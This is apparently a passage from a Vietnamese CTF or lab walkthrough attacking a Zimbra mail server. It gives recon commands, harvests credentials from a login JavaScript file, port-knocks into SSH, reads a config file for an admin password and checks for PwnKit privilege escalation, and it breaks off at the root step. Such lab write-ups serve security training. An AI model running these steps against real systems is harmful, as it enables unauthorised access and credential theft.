
### 4.1 Recon

```bash
nmap -Pn -sS -sV -p<PORTS> HOST
curl -sI http://HOST:PORT/zimbra/ | grep -Ei 'Server|X-Zimbra'
snmpwalk -v2c -c <COMMUNITY> HOST 1.3.6.1.2.1.1
```

Kỳ vọng:

- SSH port closed/filtered; các port web/mail mở.
- `X-Zimbra-Version: 8.8.15_GA_4177`, `Server: nginx`.
- SNMP: `Zimbra Collaboration Suite 8.8.15_GA_4177 (<HOSTNAME>)`.

Ghi chú: SSH đóng trên một mail server Linux là bất thường → nghi port-knocking. SNMP không lộ user hay sequence.

### 4.2 Clue pre-auth trong JS

```bash
curl -s http://HOST:PORT/zimbra/ | grep -i 'assets/login.js'
# <!-- Ops: mailbox export metadata is kept in assets/login.js (build 20261113). -->

curl -s http://HOST:PORT/zimbra/assets/login.js | grep -A3 -i 'OPS NOTE\|mailbox'
```

Kết quả:

```
* mailbox.<USER1> = <USER1>
* mailbox.<USER1>.password = <PASSWORD1>
* OPS NOTE: SSH is closed by default. Remote administration uses port-knocking:
*   <KNOCK_PORT_1>, <KNOCK_PORT_2>, <KNOCK_PORT_3>   (then connect to the SSH port within 10 seconds)
```

Cách tìm nếu không có comment dẫn đường: đọc source trang login → liệt kê mọi `<script src>` → tải hết file JS → grep `pass|user|admin|knock`.

### 4.3 Knock + SSH <USER1>

```bash
nc -z -w3 HOST PORT && echo OPEN || echo CLOSED   # CLOSED
knock HOST <KNOCK_PORT_1> <KNOCK_PORT_2> <KNOCK_PORT_3>
nc -z -w3 HOST PORT && echo OPEN_AFTER_KNOCK       # OPEN_AFTER_KNOCK
ssh -p PORT <USER1>@HOST
```

Trong shell `<USER1>`:

```bash
id; hostname
cat /etc/mail/mail.conf
cat /home/<USER1>/local.txt
```

Kỳ vọng:

```
uid=1000(<USER1>) gid=1000(<USER1>) groups=1000(<USER1>)
<HOSTNAME>
[imap]
admin_user = <USER2>
admin_password = <PASSWORD2>
BTL2026{...}
```

Lỗi thường gặp:

- Sai thứ tự knock → không mở.
- Quá 10 giây mới `ssh` → rule đã bị xoá. Cửa sổ này chỉ cần cho TCP handshake; phiên đã mở không bị cắt.
- Rule cấp theo IP nguồn; kiểm tra `ip route get HOST` xem có đi ra đúng NIC Zone 1 không.
- Nếu SSH port đã OPEN **trước** khi knock → ufw policy bị reset về ACCEPT, bỏ qua bước knock.
- `ssh` trả về ngay, rc=6, không output → thiếu host key: thêm `-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null`.

### 4.4 Sang <USER2>

```bash
knock HOST <KNOCK_PORT_1> <KNOCK_PORT_2> <KNOCK_PORT_3>
ssh -p PORT <USER2>@HOST
```

Kiểm tra dấu hiệu privesc:

```bash
uname -r                # 5.4.0-90-generic
pkexec --version        # 0.105
ls -l /usr/bin/pkexec   # -rwsr-xr-x
command -v gcc          # /usr/bin/gcc
```

### 4.5 Pwnkit → root
